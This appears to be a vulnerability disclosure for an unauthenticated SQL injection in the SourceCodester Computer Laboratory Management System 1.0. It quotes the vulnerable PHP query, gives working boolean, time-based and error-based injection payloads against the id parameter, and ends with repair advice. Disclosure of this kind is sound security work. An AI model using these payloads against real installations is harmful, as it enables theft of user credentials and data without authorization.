# SourceCodester Computer Laboratory Management System using PHP and MySQL 1.0 /admin/index.php?page=user/manage_user&id= SQL injection (Unauthenticated)

# NAME OF AFFECTED PRODUCT(S)

- Computer Laboratory Management System using PHP and MySQL

## Vendor Homepage

- https://www.sourcecodester.com/php/17268/computer-laboratory-management-system-using-php-and-mysql.html

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

- qwer1230011108

## Vulnerable File

- /admin/index.php?page=user/manage_user.php (+item/manage_item.php, item/view_item.php, damage/view_damage.php)

## VERSION(S)

- 1.0 (current public download, 2026-12)

## Software Link

- https://www.sourcecodester.com/download-code?nid=17268

# PROBLEM TYPE

## Vulnerability Type

- SQL injection (Unauthenticated, boolean-based, time-based and error-based) — CWE-89

## Root Cause

- A SQL injection vulnerability was found in the administrative fragments of the 'Computer Laboratory Management System using PHP and MySQL' project. The `admin/index.php` router loads any `page=` fragment without an authentication check, and the fragments interpolate the `id` GET parameter directly into quoted SQL:

```php
// admin/user/manage_user.php:3
$user = $conn->query("SELECT * FROM users where id ='{$_GET['id']}' ");
```

## Impact

- Attackers can extract the full database without any credentials — users table (password material), laboratory item inventory and damage records — via blind and error-based injection, posing a serious threat to business data and account security.

# DESCRIPTION

- During the security review of "Computer Laboratory Management System using PHP and MySQL", a critical SQL injection vulnerability was discovered in the administrative fragment files reachable through the unauthenticated `admin/index.php?page=` router. The `id` parameter is concatenated into queries without parameter binding. Immediate remedial measures are needed.

# No login or authorization is required to exploit this vulnerability

# Vulnerability details and POC

## Vulnerable location:

- `id` parameter (GET) via `admin/index.php?page=user/manage_user`

## Payload:

```
GET /admin/index.php?page=user/manage_user&id=1' AND '1'='1  -> 25542 bytes (TRUE)
GET /admin/index.php?page=user/manage_user&id=1' AND '1'='2  -> 25591 bytes (FALSE)
GET /admin/index.php?page=user/manage_user&id=1' AND SLEEP(5)-- -  -> 5.07s elapsed
GET /admin/index.php?page=user/manage_user&id=1' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))-- -
   -> XPATH error echoes: ~8.0.12~
```

Local instance http://127.0.0.1:8167/ — no cookies sent, all requests to 127.0.0.1 only.

## The following are screenshots of some specific information obtained from testing and running with the verification script:

```bash
    python -I scripts/_lms_poc.py
```

![未认证访问 manage_user 表单（真实系统页面）](img/f01-manage-user-unauth.png)

# Suggested repair

1. **Use prepared statements and parameter binding** for every id lookup.
2. **Authenticate the router:** admin/index.php must enforce a session before including any fragment.
3. **Input validation:** cast ids to integers.
4. **Regular security audits** of the shared template family.
